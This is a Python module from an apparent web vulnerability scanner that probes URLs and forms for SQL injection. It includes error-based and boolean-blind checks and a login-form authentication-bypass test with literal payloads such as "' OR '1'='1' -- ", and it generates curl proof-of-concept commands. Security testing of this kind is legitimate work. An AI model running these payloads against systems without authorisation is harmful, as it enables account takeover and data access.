import requests
import time
from typing import List, Dict, Any, Optional
from urllib.parse import urljoin

# Local application imports
from .common.payloads import PAYLOADS
from .common.utils import (
    get_url_params, 
    build_url_with_payload, 
    get_injectable_fields, 
    get_authenticated_session, 
    generate_curl_poc
)

DB_ERROR_INDICATORS = [
    "sql syntax", "mysql", "unclosed quotation", "odbc driver", 
    "invalid input syntax", "you have an error in your sql syntax",
    "ora-009", "microsoft ole db provider for odbc drivers",
    "syntax error at or near"
]

def check_sqli_in_login_form(base_url: str, form_details: Dict[str, Any], verify_ssl: bool, auth: Optional[Dict[str, Any]] = None) -> List[Dict]:
    """
    Tests for ERROR-BASED SQL Injection specifically in login forms.
    """
    findings = []
    session = get_authenticated_session(auth)
    action_url = urljoin(base_url, form_details.get("action", ""))
    # --- MODIFIED: Correctly use the method discovered by the crawler ---
    method = form_details.get("method", "get").lower()

    username_fields = {'username', 'user', 'email', 'login', 'userid', 'user_id'}
    password_fields = {'password', 'pass', 'passwd', 'user_password'}
    
    user_field_name, pass_field_name = None, None
    for inp in form_details.get("inputs", []):
        name = inp.get("name", "").lower()
        if name in username_fields: user_field_name = inp.get("name")
        if name in password_fields: pass_field_name = inp.get("name")

    if not user_field_name or not pass_field_name:
        return []

    for payload in PAYLOADS["sqli_error"]:
        form_data = { user_field_name: payload, pass_field_name: "password123" }
        for inp in form_details.get("inputs", []):
            if inp.get("name") not in form_data:
                form_data[inp.get("name")] = "test"
        
        try:
            # --- MODIFIED: Handle both GET and POST correctly ---
            response = session.request(method, action_url, params=form_data if method == 'get' else None, data=form_data if method == 'post' else None, timeout=10, verify=verify_ssl)
            for error in DB_ERROR_INDICATORS:
                if error in response.text.lower():
                    findings.append({
                        "type": "SQL Injection (Login Form - Error)", "severity": "Critical",
                        "url": action_url, "payload": payload,
                        "evidence": f"Injected into field '{user_field_name}' and triggered database error: '{error}'.",
                        "poc": generate_curl_poc(url=action_url, method=method, data=form_data, auth=auth)
                    })
                    return findings
        except requests.RequestException:
            continue
    return findings

# --- NEW: Specialized function for detecting authentication bypass ---
def check_sqli_bypass_in_login_form(base_url: str, form_details: Dict[str, Any], verify_ssl: bool, auth: Optional[Dict[str, Any]] = None) -> List[Dict]:
    """
    Tests for BOOLEAN-BASED SQL Injection in login forms that lead to an auth bypass.
    """
    findings = []
    session = get_authenticated_session(auth)
    action_url = urljoin(base_url, form_details.get("action", ""))
    method = form_details.get("method", "get").lower()

    username_fields = {'username', 'user', 'email', 'login', 'userid', 'user_id'}
    password_fields = {'password', 'pass', 'passwd', 'user_password'}
    
    user_field_name, pass_field_name = None, None
    for inp in form_details.get("inputs", []):
        name = inp.get("name", "").lower()
        if name in username_fields: user_field_name = inp.get("name")
        if name in password_fields: pass_field_name = inp.get("name")

    if not user_field_name or not pass_field_name:
        return []

    # Use boolean payloads that are always true
    bypass_payloads = ["' OR '1'='1' -- ", "' OR 1=1-- ", "' OR 'x'='x' -- "]
    
    for payload in bypass_payloads:
        form_data = { user_field_name: payload, pass_field_name: "anypassword" }
        try:
            # We explicitly do NOT follow redirects, so we can analyze the 302 response
            response = session.request(method, action_url, params=form_data if method == 'get' else None, data=form_data if method == 'post' else None, timeout=10, verify=verify_ssl, allow_redirects=False)

            # Check for indicators of a successful login
            is_redirect = response.status_code in [301, 302, 303, 307, 308]
            has_session_cookie = 'Set-Cookie' in response.headers
            redirect_location = response.headers.get("Location", "")
            is_plausible_redirect = "dashboard" in redirect_location or "account" in redirect_location or redirect_location == "/"

            if is_redirect and is_plausible_redirect or has_session_cookie:
                findings.append({
                    "type": "Authentication Bypass (SQL Injection)", "severity": "Critical",
                    "url": action_url, "payload": payload,
                    "evidence": f"Successfully bypassed login with a boolean-based payload. Server responded with status {response.status_code} and redirected to '{redirect_location}'. A new session cookie was likely set.",
                    "poc": generate_curl_poc(url=action_url, method=method, data=form_data, auth=auth)
                })
                return findings
        except requests.RequestException:
            continue
            
    return findings

# ... (rest of the file is unchanged) ...
def check_sql_injection_in_url(url: str, verify_ssl: bool, auth: Optional[Dict[str, Any]] = None) -> List[Dict]:
    # ... code is unchanged ...
    findings = []
    session = get_authenticated_session(auth)
    params = get_url_params(url)

    for param in params:
        for payload in PAYLOADS["sqli_error"]:
            test_url = build_url_with_payload(url, param, payload)
            try:
                response = session.get(test_url, timeout=5, verify=verify_ssl, allow_redirects=False)
                for error in DB_ERROR_INDICATORS:
                    if error in response.text.lower():
                        findings.append({
                            "type": "SQL Injection (Error-Based)", "severity": "Critical",
                            "url": test_url, "payload": payload,
                            "evidence": f"Detected database error: '{error}'.",
                            "poc": generate_curl_poc(url=test_url, auth=auth)
                        })
                        return findings
            except requests.RequestException:
                continue
    return findings

def check_boolean_based_sqli_in_url(url: str, verify_ssl: bool, auth: Optional[Dict[str, Any]] = None) -> List[Dict]:
    # ... code is unchanged ...
    findings = []
    session = get_authenticated_session(auth)
    params = get_url_params(url)

    for param in params:
        for payload_pair in PAYLOADS["sqli_boolean"]:
            true_payload, false_payload = payload_pair["true"], payload_pair["false"]
            true_url = build_url_with_payload(url, param, true_payload)
            false_url = build_url_with_payload(url, param, false_payload)
            
            try:
                true_res = session.get(true_url, timeout=7, verify=verify_ssl)
                false_res = session.get(false_url, timeout=7, verify=verify_ssl)

                if true_res.ok and false_res.ok and len(true_res.text) != len(false_res.text):
                    findings.append({
                        "type": "SQL Injection (Boolean-Based Blind)", "severity": "Critical",
                        "url": true_url, "payload": true_payload,
                        "evidence": "Server responses for logically TRUE and FALSE conditions were different, indicating a blind SQLi vulnerability.",
                        "poc": generate_curl_poc(url=true_url, auth=auth)
                    })
                    return findings
            except requests.RequestException:
                continue
    return findings

def check_sqli_in_form(base_url: str, form_details: Dict[str, Any], verify_ssl: bool, auth: Optional[Dict[str, Any]] = None) -> List[Dict]:
    # ... code is unchanged ...
    findings = []
    session = get_authenticated_session(auth)
    action_url = urljoin(base_url, form_details.get("action", ""))
    method = form_details.get("method", "get").lower()
    injectable_fields = get_injectable_fields(form_details)

    for input_field in injectable_fields:
        input_name = input_field.get("name")
        if not input_name: continue

        for payload in PAYLOADS["sqli_error"]:
            form_data = {field.get("name"): payload if field.get("name") == input_name else field.get("value", "test")
                         for field in form_details.get("inputs", []) if field.get("name")}
            
            try:
                response = session.request(method, action_url, data=form_data if method == 'post' else None, params=form_data if method == 'get' else None, timeout=10, verify=verify_ssl)
                for error in DB_ERROR_INDICATORS:
                    if error in response.text.lower():
                        findings.append({
                            "type": "SQL Injection (Error-Based, Form)", "severity": "Critical",
                            "url": action_url, "payload": payload,
                            "evidence": f"Field '{input_name}' returned database error '{error}'.",
                            "poc": generate_curl_poc(url=action_url, method=method, data=form_data, auth=auth)
                        })
                        return findings
            except requests.RequestException:
                continue
    return findings